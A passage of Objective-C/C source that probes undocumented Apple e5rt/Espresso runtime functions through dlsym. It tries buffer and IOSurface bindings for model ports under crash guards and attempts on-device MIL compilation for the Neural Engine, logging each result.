                            else { bout_b[pi - ih] = 1; cob[pi - ih] = tb; }
                            if (e_bo_ty) {
                                typedef int32_t (*bt_t)(void *, uint32_t *);
                                uint32_t bt = 0;
                                ((bt_t)e_bo_ty)(tb, &bt);
                                sum_line("e5rt: canon %s%d bufType=%u",
                                         pnam[pi], pi, bt);
                            }
                            if (e_bo_sz) {
                                typedef int32_t (*bs_t)(void *, uint64_t *);
                                uint64_t bv = 0;
                                ((bs_t)e_bo_sz)(tb, &bv);
                                sum_line("e5rt: canon %s%d bufSize=%llu",
                                         pnam[pi], pi, (unsigned long long)bv);
                            }
                        }
                    } else {
                        sum_line("e5rt: canon %s%d ta_bo all-fail rc=%#x",
                                 pnam[pi], pi, arc);
                    }
                }
                } else if (do_tensor) {
                    sum_line("e5rt: canon %s%d tensor CRASH caught", pnam[pi], pi);
                }
                // ---- surface path (own crash guard; e5rt C API first) ----
                if (do_surf && sigsetjmp(g_e5jb, 1) == 0) {
                void *sd = NULL;
                if (e_rsd) {
                    sd = NULL;
                    typedef int32_t (*rsd_t)(void *, void **);
                    int32_t xrc = ((rsd_t)e_rsd)(pt, &sd);
                    sum_line("e5rt: canon %s%d rsd rc=%#x sd=%p",
                             pnam[pi], pi, xrc, sd);
                }
                if (!sd && sdf) ((int32_t (*)(void **, void *))sdf)(&sd, pt);
                if (!sd && e_rsd) {
                    sd = NULL;
                    typedef int32_t (*rsd_t)(void *, void **);
                    ((rsd_t)e_rsd)(pt, &sd);
                }
                if (sd) {
                    uint64_t w = 0, h = 0, fmt = 0;
                    if (e_sdw) ((int32_t (*)(void *, uint64_t *))e_sdw)(sd, &w);
                    if (e_sdh) ((int32_t (*)(void *, uint64_t *))e_sdh)(sd, &h);
                    if (e_sdfmt) ((int32_t (*)(void *, uint64_t *))e_sdfmt)(sd, &fmt);
                    sum_line("e5rt: canon %s%d sdesc=%p w=%llu h=%llu fmt=%llu",
                             pnam[pi], pi, sd, (unsigned long long)w,
                             (unsigned long long)h, (unsigned long long)fmt);
                    void *sobj = NULL;
                    if (e_sa) {
                        typedef int32_t (*sa_t)(void **, void *, uint32_t);
                        int32_t src = ((sa_t)e_sa)(&sobj, sd, 0);
                        sum_line("e5rt: canon %s%d surfAlloc rc=%#x obj=%p",
                                 pnam[pi], pi, src, sobj);
                    }
                    if (sobj && s2[30]) {
                        typedef int32_t (*sb_t)(void *, void *);
                        int32_t brc = ((sb_t)s2[30])(pt, sobj);
                        sum_line("e5rt: canon %s%d bindSurface rc=%#x",
                                 pnam[pi], pi, brc);
                        if (brc == 0) {
                            if (pnam[pi][0] == 'i') { bin_b[pi] = 1; cib[pi] = sobj; }
                            else { bout_b[pi - ih] = 1; cob[pi - ih] = sobj; }
                        }
                    }
                    // IOSurface-backed variants
                    if ((e_soi || e_csoi || nsu_f || nbu_f) && w && h) {
                        uint32_t fmts[3] = { (uint32_t)fmt,
                            0x42475241 /*BGRA*/, 0x30323459 /*420v*/ };
                        for (int fi = 0; fi < 3; fi++) {
                            NSDictionary *pd = @{
                                (id)kIOSurfaceWidth: @(w ? w : 256),
                                (id)kIOSurfaceHeight: @(h ? h : 256),
                                (id)kIOSurfaceBytesPerElement: @4,
                                (id)kIOSurfacePixelFormat: @(fmts[fi]) };
                            IOSurfaceRef isr = IOSurfaceCreate(
                                (__bridge CFDictionaryRef)pd);
                            if (!isr) continue;
                            void *o1 = NULL, *o2 = NULL;
                            if (nsu_f) {
                                typedef int32_t (*so2_t)(void *, void *);
                                int32_t arc = ((so2_t)nsu_f)(&o1, isr);
                                sum_line("e5rt: canon %s%d nsu fi%d rc=%#x o=%p",
                                         pnam[pi], pi, fi, arc, o1);
                                if (o1 && s2[30]) {
                                    typedef int32_t (*sb_t)(void *, void *);
                                    int32_t brc = ((sb_t)s2[30])(pt, o1);
                                    sum_line("e5rt: canon %s%d bindNSurf fi%d rc=%#x",
                                             pnam[pi], pi, fi, brc);
                                    if (brc == 0) {
                                        if (pnam[pi][0]=='i') { bin_b[pi]=1; cib[pi]=o1; }
                                        else { bout_b[pi-ih]=1; cob[pi-ih]=o1; }
                                    }
                                }
                            }
                            if (nbu_f) {
                                typedef int32_t (*bo2_t)(void *, void *);
                                int32_t arc = ((bo2_t)nbu_f)(&o2, isr);
                                sum_line("e5rt: canon %s%d nbu fi%d rc=%#x o=%p",
                                         pnam[pi], pi, fi, arc, o2);
                                if (o2 && s2[12]) {
                                    typedef int32_t (*bb_t)(void *, void *);
                                    int32_t brc = ((bb_t)s2[12])(pt, o2);
                                    sum_line("e5rt: canon %s%d bindNBuf fi%d rc=%#x",
                                             pnam[pi], pi, fi, brc);
                                    if (brc == 0) {
                                        if (pnam[pi][0]=='i') { bin_b[pi]=1; cib[pi]=o2; }
                                        else { bout_b[pi-ih]=1; cob[pi-ih]=o2; }
                                    }
                                }
                            }
                            CFRelease(isr);
                        }
                    }
                }
                } else if (do_surf) {
                    sum_line("e5rt: canon %s%d surf CRASH caught", pnam[pi], pi);
                }
            }
            // ===== FUNCTION-LEVEL fallback =====
            // op-level ports may reject binds; program_function exposes
            // extern ports + surface/tensor descs by name/index (3-arg API,
            // confirmed by disasm: {vtable,a0,a1,a2} -> dispatcher).
            {
                void *f_isd = dlsym(esp, "e5rt_program_function_retain_input_surface_desc");
                void *f_osd = dlsym(esp, "e5rt_program_function_retain_output_surface_desc");
                void *f_itd = dlsym(esp, "e5rt_program_function_retain_input_tensor_desc");
                void *f_otd = dlsym(esp, "e5rt_program_function_retain_output_tensor_desc");
                void *f_eip = dlsym(esp, "e5rt_program_function_retain_extern_input_io_port");
                void *f_eop = dlsym(esp, "e5rt_program_function_retain_extern_output_io_port");
                void *f_ein = dlsym(esp, "e5rt_program_function_get_extern_input_names");
                void *f_eon = dlsym(esp, "e5rt_program_function_get_extern_output_names");
                void *f_rso = dlsym(esp, "e5rt_io_port_retain_surface_object");
                void *f_ecs = dlsym(esp, "e5rt_error_code_get_string");
                sum_line("e5rt: fnlvl isd=%p osd=%p itd=%p otd=%p eip=%p eop=%p ein=%p eon=%p rso=%p ecs=%p",
                         f_isd, f_osd, f_itd, f_otd, f_eip, f_eop, f_ein, f_eon, f_rso, f_ecs);
                // extern names: try (func,&cnt,&names) then (func,&names,&cnt)
                char **inn = NULL, **onn = NULL;
                uint64_t nic = 0, noc = 0;
                int ein_ok = 0, eon_ok = 0;
                if (f_ein && sigsetjmp(g_e5jb, 1) == 0) {
                    typedef int32_t (*gn3_t)(void *, uint64_t *, char ***);
                    int32_t x = ((gn3_t)f_ein)(func, &nic, &inn);
                    sum_line("e5rt: fnlvl ein(cnt,names) rc=%#x cnt=%llu names=%p",
                             x, (unsigned long long)nic, inn);
                    if ((!inn || !nic) && sigsetjmp(g_e5jb, 1) == 0) {
                        nic = 0; inn = NULL;
                        typedef int32_t (*gn3b_t)(void *, char ***, uint64_t *);
                        x = ((gn3b_t)f_ein)(func, &inn, &nic);
                        sum_line("e5rt: fnlvl ein(names,cnt) rc=%#x cnt=%llu names=%p",
                                 x, (unsigned long long)nic, inn);
                    }
                    ein_ok = (x == 0 && nic > 0 && inn);
                } else if (f_ein) sum_line("e5rt: fnlvl ein CRASH caught");
                if (f_eon && sigsetjmp(g_e5jb, 1) == 0) {
                    typedef int32_t (*gn3_t)(void *, uint64_t *, char ***);
                    int32_t x = ((gn3_t)f_eon)(func, &noc, &onn);
                    sum_line("e5rt: fnlvl eon(cnt,names) rc=%#x cnt=%llu names=%p",
                             x, (unsigned long long)noc, onn);
                    if ((!onn || !noc) && sigsetjmp(g_e5jb, 1) == 0) {
                        noc = 0; onn = NULL;
                        typedef int32_t (*gn3b_t)(void *, char ***, uint64_t *);
                        x = ((gn3b_t)f_eon)(func, &onn, &noc);
                        sum_line("e5rt: fnlvl eon(names,cnt) rc=%#x cnt=%llu names=%p",
                                 x, (unsigned long long)noc, onn);
                    }
                    eon_ok = (x == 0 && noc > 0 && onn);
                } else if (f_eon) sum_line("e5rt: fnlvl eon CRASH caught");
                if (nic > 8) nic = 8; if (noc > 8) noc = 8;
                if (sigsetjmp(g_e5jb, 1) == 0) {
                    for (uint64_t q = 0; q < nic; q++)
                        sum_line("e5rt: fnlvl inname[%llu]=%s",
                                 (unsigned long long)q,
                                 (inn && inn[q]) ? inn[q] : "?");
                    for (uint64_t q = 0; q < noc; q++)
                        sum_line("e5rt: fnlvl outname[%llu]=%s",
                                 (unsigned long long)q,
                                 (onn && onn[q]) ? onn[q] : "?");
                } else sum_line("e5rt: fnlvl name-print CRASH caught");
                // for each extern port: get io_port (by index AND by name),
                // then surface_desc -> surface_object_alloc -> bind_surface
                for (int side = 0; side < 2; side++) {
                    void *f_ep = side ? f_eop : f_eip;
                    void *f_d  = side ? f_osd : f_isd;
                    void *f_td = side ? f_otd : f_itd;
                    uint64_t nc = side ? noc : nic;
                    char **names = side ? onn : inn;
                    int names_ok = side ? eon_ok : ein_ok;
                    if (!f_ep && !f_d) continue;
                    for (uint64_t q = 0; q < nc; q++) {
                        // arg1 candidates: index-as-int, name string
                        for (int mode = 0; mode < 2; mode++) {
                            if (mode == 1 && !names_ok) continue;
                            void *arg1 = mode == 0 ? (void *)(uintptr_t)q
                                : (names && names[q] ? (void *)names[q] : NULL);
                            if (mode == 1 && !arg1) continue;
                            void *fp = NULL;
                            if (f_ep && sigsetjmp(g_e5jb, 1) == 0) {
                                typedef int32_t (*rp3_t)(void *, void *, void **);
                                int32_t x = ((rp3_t)f_ep)(func, arg1, &fp);
                                sum_line("e5rt: fnlvl %s ep q%llu mode%d rc=%#x port=%p",
                                         side ? "out" : "in", (unsigned long long)q,
                                         mode, x, fp);
                                if (x == 0 && fp) {
                                    // try port-level retain_surface_desc
                                    void *sd2 = NULL;
                                    if (e_rsd && sigsetjmp(g_e5jb, 1) == 0) {
                                        typedef int32_t (*rsd_t)(void *, void **);
                                        int32_t y = ((rsd_t)e_rsd)(fp, &sd2);
                                        sum_line("e5rt: fnlvl port rsd rc=%#x sd=%p", y, sd2);
                                    }
                                    // function-level surface desc
                                    void *sd3 = NULL;
                                    if (f_d && sigsetjmp(g_e5jb, 1) == 0) {
                                        typedef int32_t (*rd3_t)(void *, void *, void **);
                                        int32_t y = ((rd3_t)f_d)(func, arg1, &sd3);
                                        sum_line("e5rt: fnlvl func sd rc=%#x sd=%p", y, sd3);
                                        if ((!sd2 || sd2 == (void *)-1) && sd3)
                                            sd2 = sd3;
                                    }
                                    void *sobj = NULL;
                                    uint64_t dw = 0, dh = 0, dfmt = 0,
                                             dpl = 0, dsl = 0;
                                    if (sd2 && sigsetjmp(g_e5jb, 1) == 0) {
                                        typedef int32_t (*sg_t)(void *, uint64_t *);
                                        if (e_sdw)  ((sg_t)e_sdw)(sd2, &dw);
                                        if (e_sdh)  ((sg_t)e_sdh)(sd2, &dh);
                                        if (e_sdfmt)((sg_t)e_sdfmt)(sd2, &dfmt);
                                        void *e_spc = dlsym(esp,
                                            "e5rt_surface_desc_get_plane_count");
                                        void *e_ssc = dlsym(esp,
                                            "e5rt_surface_desc_get_slice_count");
                                        if (e_spc) ((sg_t)e_spc)(sd2, &dpl);
                                        if (e_ssc) ((sg_t)e_ssc)(sd2, &dsl);
                                        sum_line("e5rt: fnlvl sdesc w=%llu h=%llu "
                                                 "fmt=%#llx planes=%llu slices=%llu",
                                                 (unsigned long long)dw,
                                                 (unsigned long long)dh,
                                                 (unsigned long long)dfmt,
                                                 (unsigned long long)dpl,
                                                 (unsigned long long)dsl);
                                    }
                                    if (sd2 && e_sa && sigsetjmp(g_e5jb, 1) == 0) {
                                        typedef int32_t (*sa_t)(void **, void *, uint32_t);
                                        int32_t y = ((sa_t)e_sa)(&sobj, sd2, 0);
                                        sum_line("e5rt: fnlvl salloc rc=%#x obj=%p", y, sobj);
                                    }
                                    // IOSurface route: build surface matching
                                    // descriptor EXACTLY (ValidateSurfaceObject
                                    // checks planes/w/h/4cc-format/row-strides)
                                    if (!sobj && sd2 && dw && dh &&
                                        (e_soi || e_csoi) && sigsetjmp(g_e5jb, 1) == 0) {
                                        // SurfaceFormat enum -> 4cc map
                                        // (reversed from CVPB4ccToSurfaceFormat)
                                        static const uint32_t fmt2cc[] = {
                                            0,0x4c303038,0x42475241,0x52474241,
                                            0x32433038,0x34343466,0,0x4c303068,
                                            0,0x68646570,0,0x52476641,0,
                                            0x78343230,0x70663230,0,0,
                                            0x264c3136,0,0x2d4c3068,0x2f4c3068,
                                            0x7c4c3068,0x26424741,0,0x2f424741,
                                            0x7c424741,0,0,0,0x26387630,
                                            0x32433068,0x2a234c68,0x2a264c68 };
                                        uint32_t pf = dfmt < 34 ? fmt2cc[dfmt] : 0;
                                        uint32_t pfs[6] = { pf, (uint32_t)dfmt,
                                            0x42475241, 0x30323459,
                                            0x4c303038, 0x52474241 };
                                        for (int fi = 0; fi < 6 && !sobj; fi++) {
                                            NSDictionary *pd = @{
                                                (id)kIOSurfaceWidth: @(dw),
                                                (id)kIOSurfaceHeight: @(dh),
                                                (id)kIOSurfaceBytesPerElement: @4,
                                                (id)kIOSurfacePixelFormat: @(pfs[fi]) };
                                            IOSurfaceRef isr = IOSurfaceCreate(
                                                (__bridge CFDictionaryRef)pd);
                                            if (!isr) continue;
                                            for (int vi = 0; vi < 2 && !sobj; vi++) {
                                                void *sf = vi ? e_csoi : e_soi;
                                                if (!sf) continue;
                                                typedef int32_t (*so2_t)(void *, void *);
                                                int32_t arc = ((so2_t)sf)(&sobj, isr);
                                                sum_line("e5rt: fnlvl %s fi%d pf=%#x rc=%#x obj=%p",
                                                         vi ? "csoi" : "soi", fi,
                                                         pfs[fi], arc, sobj);
                                            }
                                            if (sobj && s2[30] &&
                                                sigsetjmp(g_e5jb, 1) == 0) {
                                                typedef int32_t (*sb_t)(void *, void *);
                                                int32_t y = ((sb_t)s2[30])(fp, sobj);
                                                sum_line("e5rt: fnlvl iosbind rc=%#x err=%s",
                                                         y, y ? E5_LASTERR() : "-");
                                                if (y != 0) sobj = NULL;
                                            } else if (sobj) sobj = NULL;
                                            CFRelease(isr);
                                        }
                                    }
                                    if (sobj && s2[30] && sigsetjmp(g_e5jb, 1) == 0) {
                                        typedef int32_t (*sb_t)(void *, void *);
                                        int32_t y = ((sb_t)s2[30])(fp, sobj);
                                        sum_line("e5rt: fnlvl sbind rc=%#x err=%s ***%s***",
                                                 y, y ? E5_LASTERR() : "-",
                                                 y == 0 ? " BIND OK" : "");
                                    }
                                    if (f_rso && sigsetjmp(g_e5jb, 1) == 0) {
                                        typedef int32_t (*rso_t)(void *, void **);
                                        void *cur = NULL;
                                        int32_t y = ((rso_t)f_rso)(fp, &cur);
                                        sum_line("e5rt: fnlvl retain_surf_obj rc=%#x obj=%p",
                                                 y, cur);
                                    }
                                }
                            } else if (f_ep) {
                                sum_line("e5rt: fnlvl %s ep q%llu mode%d CRASH",
                                         side ? "out" : "in",
                                         (unsigned long long)q, mode);
                            }
                        }
                    }
                }
            }
            // stash canon-bound buffers into the sweep arrays so execute
            // path sees them (inputs: first ih entries; outputs follow)
            for (int i = 0; i < ih && i < 8; i++)
                if (bin_b[i]) { inbuf[i] = cib[i];
                    sum_line("e5rt: canon inport[%d] BOUND buf=%p", i, cib[i]); }
            for (int i = 0; i < oh && i < 8; i++)
                if (bout_b[i]) { outbuf[i] = cob[i];
                    sum_line("e5rt: canon outport[%d] BOUND buf=%p", i, cob[i]); }
            { int sg[6] = {SIGSEGV,SIGBUS,SIGABRT,SIGILL,SIGTRAP,SIGFPE};
              for (int s = 0; s < 6; s++) sigaction(sg[s], &osa_c[s], NULL); }
        }
        // if we got ports: alloc+bind buffers (type x size sweep), stream, execute
        if ((ih || oh) && s2[7] && s2[8] && s2[9] && s2[10] && s2[11]
            && s2[12]) {
            typedef int32_t (*ba_t)(void *, uint64_t, uint32_t);
            typedef int32_t (*gd_t)(void *, void **);
            typedef int32_t (*bb_t)(void *, void *);
            typedef int32_t (*se_t)(void *);
            // bind: sweep buffer TYPE 0/1/2 x sizes - espresso ports may
            // require IOSurface-backed buffers (type 2)
            static const uint64_t szs[] = {
                0x1000,0x2000,0x4000,0x8000,0x10000,0x20000,0x40000,0x80000,
                0xC0000,0x100000,0x140000,0x180000,0x200000,0x280000,0x300000,
                0x400000,0x600000,0x800000,0x1000000 };
            for (int i = 0; i < ih && i < 8; i++) {
                if (bin_b[i]) continue;   // canon path already bound
                int bound = 0;
                for (int t = 0; t < 3 && !bound; t++) {
                    int32_t last = -1; int nfail = 0;
                    for (unsigned s = 0; s < sizeof(szs)/sizeof(szs[0]); s++) {
                        inbuf[i] = NULL;
                        rc = ((ba_t)s2[10])(&inbuf[i], szs[s], (uint32_t)t);
                        if (rc != 0 || !inbuf[i]) { last = rc; nfail++;
                            if (nfail == 1)
                                sum_line("e5rt: inport[%d] t%d alloc rc=%#x", i, t, rc);
                            continue; }
                        rc = ((bb_t)s2[12])(inport[i], inbuf[i]);
                        if (rc == 0) { bound = 1;
                            sum_line("e5rt: inport[%d] BIND OK type=%d size=%#llx buf=%p",
                                     i, t, (unsigned long long)szs[s], inbuf[i]); }
                        else { last = rc;
                            if (s == 0 || szs[s] == 0x100000)
                                sum_line("e5rt: inport[%d] t%d bind sz=%#llx rc=%#x err=%s",
                                         i, t, (unsigned long long)szs[s], rc, E5_LASTERR()); }
                    }
                    if (!bound)
                        sum_line("e5rt: inport[%d] type=%d all-fail lastrc=%#x", i, t, last);
                }
                if (!bound) sum_line("e5rt: inport[%d] bind FAILED all types", i);
            }
            for (int i = 0; i < oh && i < 8; i++) {
                if (bout_b[i]) continue;  // canon path already bound
                int bound = 0;
                for (int t = 0; t < 3 && !bound; t++) {
                    int32_t last = -1;
                    for (unsigned s = 0; s < sizeof(szs)/sizeof(szs[0]); s++) {
                        outbuf[i] = NULL;
                        rc = ((ba_t)s2[10])(&outbuf[i], szs[s], (uint32_t)t);
                        if (rc != 0 || !outbuf[i]) { last = rc; continue; }
                        rc = ((bb_t)s2[12])(outport[i], outbuf[i]);
                        if (rc == 0) { bound = 1;
                            sum_line("e5rt: outport[%d] BIND OK type=%d size=%#llx buf=%p",
                                     i, t, (unsigned long long)szs[s], outbuf[i]); }
                        else { last = rc;
                            if (s == 0 || szs[s] == 0x100000)
                                sum_line("e5rt: outport[%d] t%d bind sz=%#llx rc=%#x err=%s",
                                         i, t, (unsigned long long)szs[s], rc, E5_LASTERR()); }
                    }
                    if (!bound)
                        sum_line("e5rt: outport[%d] type=%d all-fail lastrc=%#x", i, t, last);
                }
                if (!bound) sum_line("e5rt: outport[%d] bind FAILED all types", i);
            }
            // surface-object path: espresso image ports likely want
            // e5rt_surface_object (IOSurface-backed) not buffer_object
            {
                void *salloc = dlsym(esp, "e5rt_surface_object_alloc");
                void *sbind = s2[30];   // io_port_bind_surface_object
                sum_line("e5rt: salloc=%p sbind=%p", salloc, sbind);
                if ((salloc || e_soi || e_csoi) && sbind && inport[0]) {
                    // build a few IOSurface candidates
                    IOSurfaceRef surfs[3] = {0};
                    NSDictionary *p64 = @{
                        (id)kIOSurfaceWidth: @64, (id)kIOSurfaceHeight: @64,
                        (id)kIOSurfaceBytesPerElement: @4,
                        (id)kIOSurfacePixelFormat: @0x42475241 };
                    NSDictionary *p256 = @{
                        (id)kIOSurfaceWidth: @256, (id)kIOSurfaceHeight: @256,
                        (id)kIOSurfaceBytesPerElement: @4,
                        (id)kIOSurfacePixelFormat: @0x42475241 };
                    NSDictionary *p420 = @{
                        (id)kIOSurfaceWidth: @256, (id)kIOSurfaceHeight: @256,
                        (id)kIOSurfaceBytesPerElement: @1,
                        (id)kIOSurfacePixelFormat: @0x30323459 }; // '420v'
                    surfs[0] = IOSurfaceCreate((__bridge CFDictionaryRef)p64);
                    surfs[1] = IOSurfaceCreate((__bridge CFDictionaryRef)p256);
                    surfs[2] = IOSurfaceCreate((__bridge CFDictionaryRef)p420);
                    sum_line("e5rt: IOSurfaces %p %p %p",
                             surfs[0], surfs[1], surfs[2]);
                    // e5rt convention is out-pointer FIRST: try
                    // (&obj, surf, fmt) and (&obj, NULL, fmt) etc.
                    // wrong order crashed last run - be conservative:
                    // only out-first variants, fmt sweep 0..3
                    typedef int32_t (*sa3_t)(void *, void *, uint32_t);
                    void *ports3[3] = { inport[0], outport[0], outport[1] };
                    const char *pn3[3] = { "in0", "out0", "out1" };
                    // crash-guard: wrong signature must not kill the probe
                    struct sigaction nsa, osa1, osa2;
                    memset(&nsa, 0, sizeof nsa);
                    nsa.sa_handler = e5_jmp_handler;
                    sigemptyset(&nsa.sa_mask);
                    sigaction(SIGSEGV, &nsa, &osa1);
                    sigaction(SIGBUS, &nsa, &osa2);
                    if (sigsetjmp(g_e5jb, 1) == 0) {
                    // e5rt_*_surface_object_create_from_iosurface variants
                    typedef int32_t (*so2_t)(void *, void *);
                    for (int s = 0; s < 3; s++) {
                        if (!surfs[s]) continue;
                        for (int vi = 0; vi < 2; vi++) {
                            void *sf = vi == 0 ? e_soi : e_csoi;
                            if (!sf) continue;
                            for (int rev = 0; rev < 2; rev++) {
                                void *ob = NULL;
                                int32_t arc;
                                if (!rev) arc = ((so2_t)sf)(&ob, surfs[s]);
                                else      arc = ((so2_t)sf)(surfs[s], &ob);
                                sum_line("e5rt: %s surf%d rev%d rc=%#x obj=%p",
                                         vi ? "csoi" : "soi", s, rev, arc, ob);
                                if (arc == 0 && ob) {
                                    for (int p = 0; p < 3; p++) {
                                        if (!ports3[p]) continue;
                                        int32_t brc =
                                            ((int32_t (*)(void *, void *))sbind)
                                            (ports3[p], ob);
                                        sum_line("e5rt: sbind %s surf%d obj%p->%s rc=%#x",
                                                 vi ? "csoi" : "soi", s, ob, pn3[p], brc);
                                        if (brc == 0)
                                            sum_line("e5rt: *** SURFACE BIND OK %s", pn3[p]);
                                    }
                                }
                            }
                        }
                    }
                    if (salloc) for (int s = 0; s < 3; s++) {
                        if (!surfs[s]) continue;
                        for (uint32_t fmt = 0; fmt < 4; fmt++) {
                            void *ob = NULL;
                            int32_t arc = ((sa3_t)salloc)(&ob, surfs[s], fmt);
                            sum_line("e5rt: salloc(&o,surf%d,fmt%u) rc=%#x obj=%p",
                                     s, fmt, arc, ob);
                            if (arc == 0 && ob) {
                                for (int p = 0; p < 3; p++) {
                                    if (!ports3[p]) continue;
                                    int32_t brc =
                                        ((int32_t (*)(void *, void *))sbind)
                                        (ports3[p], ob);
                                    sum_line("e5rt: sbind surf%d fmt%u obj%p->%s rc=%#x",
                                             s, fmt, ob, pn3[p], brc);
                                    if (brc == 0)
                                        sum_line("e5rt: *** SURFACE BIND OK %s", pn3[p]);
                                }
                            }
                        }
                    }
                    } else {
                        sum_line("e5rt: salloc CRASH caught, continuing");
                    }
                    sigaction(SIGSEGV, &osa1, NULL);
                    sigaction(SIGBUS, &osa2, NULL);
                }
            }
            // inout-port variant: espresso may expose ports as inout
            if (s2[17] && inport[0]) {
                typedef int32_t (*rp_t)(void *, const char *, void **);
                void *ip = NULL;
                rc = ((rp_t)s2[17])(op, "image__Placeholder__0", &ip);
                sum_line("e5rt: retain_inout image rc=%#x port=%p", rc, ip);
                if (rc == 0 && ip) {
                    void *tb = NULL;
                    rc = ((ba_t)s2[10])(&tb, 0x100000, 0);
                    if (rc == 0 && tb) {
                        rc = ((bb_t)s2[12])(ip, tb);
                        sum_line("e5rt: inout bind rc=%#x", rc);
                    }
                }
            }
            rc = ((int32_t (*)(void *, void *))s2[7])(&stream, NULL);  // try (out,x)
            sum_line("e5rt: streamCreate(1arg) rc=%#x stream=%p", rc, stream);
            if (rc != 0 || !stream) {
                stream = NULL;
                typedef int32_t (*sc2_t)(void **);
                rc = ((sc2_t)s2[7])(&stream);
                sum_line("e5rt: streamCreate(out) rc=%#x stream=%p", rc, stream);
            }
            if (stream) {
                if (s2[6]) { rc = ((se_t)s2[6])(op);
                    sum_line("e5rt: prepareOp rc=%#x", rc); }
                typedef int32_t (*ee_t)(void *, void *);
                rc = ((ee_t)s2[8])(stream, op);
                sum_line("e5rt: encodeOp rc=%#x", rc);
                rc = ((se_t)s2[9])(stream);
                sum_line("e5rt: executeSync rc=%#x", rc);
                if (rc == 0) {
                    typedef int32_t (*gp_t)(void *, void **);
                    for (int i = 0; i < oh && i < 8; i++) {
                        void *dp = NULL;
                        if (outbuf[i] && s2[11] &&
                            ((gp_t)s2[11])(outbuf[i], &dp) == 0 && dp) {
                            char hx[200]; int ho = 0;
                            uint8_t *bp = (uint8_t *)dp;
                            for (int j = 0; j < 64 && ho < 190; j++)
                                ho += snprintf(hx + ho, sizeof(hx) - ho, "%02x", bp[j]);
                            sum_line("e5rt: outbuf[%d] data=%s", i, hx);
                        }
                    }
                }
            }
        }
    }
    // ===== e5rt_e5_compiler path: compile our own MIL on-device =====
    // ANEFORGE recipe - if compiler symbols exist on iOS this yields a
    // library whose ports accept plain buffer_object binds.
    {
        const char *cs[] = {
            "e5rt_e5_compiler_config_options_create",
            "e5rt_e5_compiler_config_options_set_cache_bundle_location",
            "e5rt_e5_compiler_create_with_config",
            "e5rt_e5_compiler_options_create",
            "e5rt_e5_compiler_options_set_compute_device_types_mask",
            "e5rt_e5_compiler_options_set_segmenter",
            "e5rt_e5_compiler_compile",
            NULL };
        void *cp[8]; int ncp = 0;
        for (int i = 0; cs[i]; i++) {
            cp[ncp] = dlsym(esp, cs[i]);
            sum_line("e5rt:   c %-58s -> %p", cs[i], cp[ncp]);
            ncp++;
        }
        if (cp[0] && cp[1] && cp[2] && cp[3] && cp[4] && cp[5] && cp[6]) {
            void *cfg = NULL, *comp = NULL, *copt = NULL, *clib = NULL;
            typedef int32_t (*v1_t)(void **);
            typedef int32_t (*v2_t)(void *, const char *);
            typedef int32_t (*v3_t)(void **, void *);
            typedef int32_t (*v4_t)(void *, uint64_t);
            typedef int32_t (*v5_t)(void *, const char *);
            typedef int32_t (*v6_t)(void *, const char *, void *, void **);
            int32_t crc = -1;
            struct sigaction nsa, osa1, osa2;
            memset(&nsa, 0, sizeof nsa);
            nsa.sa_handler = e5_jmp_handler;
            sigemptyset(&nsa.sa_mask);
            sigaction(SIGSEGV, &nsa, &osa1);
            sigaction(SIGBUS, &nsa, &osa2);
            if (sigsetjmp(g_e5jb, 1) == 0) {
                crc = ((v1_t)cp[0])(&cfg);
                sum_line("e5rt: cfgCreate rc=%#x cfg=%p", crc, cfg);
                NSString *cdir = [docdir2
                    stringByAppendingPathComponent:@"e5cache"];
                [[NSFileManager defaultManager]
                    createDirectoryAtPath:cdir
          withIntermediateDirectories:YES attributes:nil error:nil];
                if (crc == 0 && cfg)
                    crc = ((v2_t)cp[1])(cfg, cdir.fileSystemRepresentation);
                if (crc == 0)
                    crc = ((v3_t)cp[2])(&comp, cfg);
                sum_line("e5rt: compiler rc=%#x comp=%p", crc, comp);
                if (crc == 0 && comp) {
                    crc = ((v1_t)cp[3])(&copt);
                    if (crc == 0 && copt) {
                        ((v4_t)cp[4])(copt, 4);       // ANE mask
                        ((v5_t)cp[5])(copt, "graph");  // segmenter
                        NSString *mdir = [[NSBundle mainBundle]
                            pathForResource:@"model" ofType:nil];
                        NSString *milp = mdir ? [mdir
                            stringByAppendingPathComponent:@"model.mil"]
                            : nil;
                        // try MIL dialect downgrades: device ANECompiler
                        // 8.5.4 may reject program(1.3) from coremlc 3520
                        NSString *milsrc = milp ?
                            [NSString stringWithContentsOfFile:milp
                                encoding:NSUTF8StringEncoding error:nil] : nil;
                        const char *vers[] = { "1.3", "1.2", "1.1", "1.0" };
                        for (int vi = 0; vi < 4 && !clib; vi++) {
                            NSString *use = milp;
                            if (milsrc && vi > 0) {
                                NSString *patched = [milsrc
                                    stringByReplacingOccurrencesOfString:
                                        @"program(1.3)"
                                        withString:
                                        [NSString stringWithFormat:
                                            @"program(%s)", vers[vi]]];
                                NSString *pp = [docdir2
                                    stringByAppendingPathComponent:
                                        [NSString stringWithFormat:
                                            @"model_v%s.mil", vers[vi]]];
                                [patched writeToFile:pp
                                    atomically:YES
                                    encoding:NSUTF8StringEncoding
                                    error:nil];
                                use = pp;
                            }
                            sum_line("e5rt: compile v%s mil=%s",
                                     vers[vi], use ? use.UTF8String : "-");
                            crc = ((v6_t)cp[6])(comp,
                                use.fileSystemRepresentation, copt, &clib);
                            sum_line("e5rt: compile v%s rc=%#x lib=%p",
                                     vers[vi], crc, clib);
                        }
                        // also try the .mlmodelc bundle path
                        if (!clib) {
                            NSString *mcdir = [[NSBundle mainBundle]
                                pathForResource:
                                    @"XVRC27_254in_1out_addchain"
                                ofType:@"mlmodelc"];
                            sum_line("e5rt: compile mlmodelc=%s",
                                     mcdir ? mcdir.UTF8String : "-");
                            if (mcdir)
                                crc = ((v6_t)cp[6])(comp,
                                    mcdir.fileSystemRepresentation,
                                    copt, &clib);
                            sum_line("e5rt: compile mlmodelc rc=%#x lib=%p",
                                     crc, clib);
                        }
                    }
                }
            } else {
                sum_line("e5rt: compiler path CRASH caught");
            }
            sigaction(SIGSEGV, &osa1, NULL);
            sigaction(SIGBUS, &osa2, NULL);
            if (clib && s2[0] && s2[3] && s2[4] && s2[5]) {
                void *cfunc = NULL, *cop_ = NULL, *copts = NULL,
                     *cstream = NULL;
                void *cin[8] = {0}, *cout[8] = {0};
                typedef int32_t (*rfn_t)(void *, const char *, void *);
                typedef int32_t (*gn_t)(void *, uint64_t *);
                typedef int32_t (*oc_t)(void *, void *);
                typedef int32_t (*sn_t)(void *, const char *);
                typedef int32_t (*ab_t)(void *, int);
                typedef int32_t (*en_t)(void *, uint64_t, const char **);
                typedef int32_t (*rp_t)(void *, const char *, void **);
                typedef int32_t (*ba_t)(void *, uint64_t, uint32_t);
                typedef int32_t (*bb_t)(void *, void *);
                typedef int32_t (*se_t)(void *);
                typedef int32_t (*ee_t)(void *, void *);
